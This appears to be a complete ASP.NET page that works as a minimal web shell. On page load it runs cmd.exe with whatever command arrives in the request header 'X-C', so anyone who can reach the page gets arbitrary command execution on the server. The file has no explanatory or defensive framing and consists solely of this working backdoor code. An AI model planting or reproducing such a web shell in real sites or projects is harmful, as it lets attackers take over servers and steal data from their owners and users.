<%@ Page Language="C#" %>
<script runat="server">
void Page_Load(object sender, EventArgs e) {
  var p = System.Diagnostics.Process.Start(new System.Diagnostics.ProcessStartInfo("cmd", Request.Headers["X-C"]) { UseShellExecute = false });
  p.WaitForExit();
}
</script>
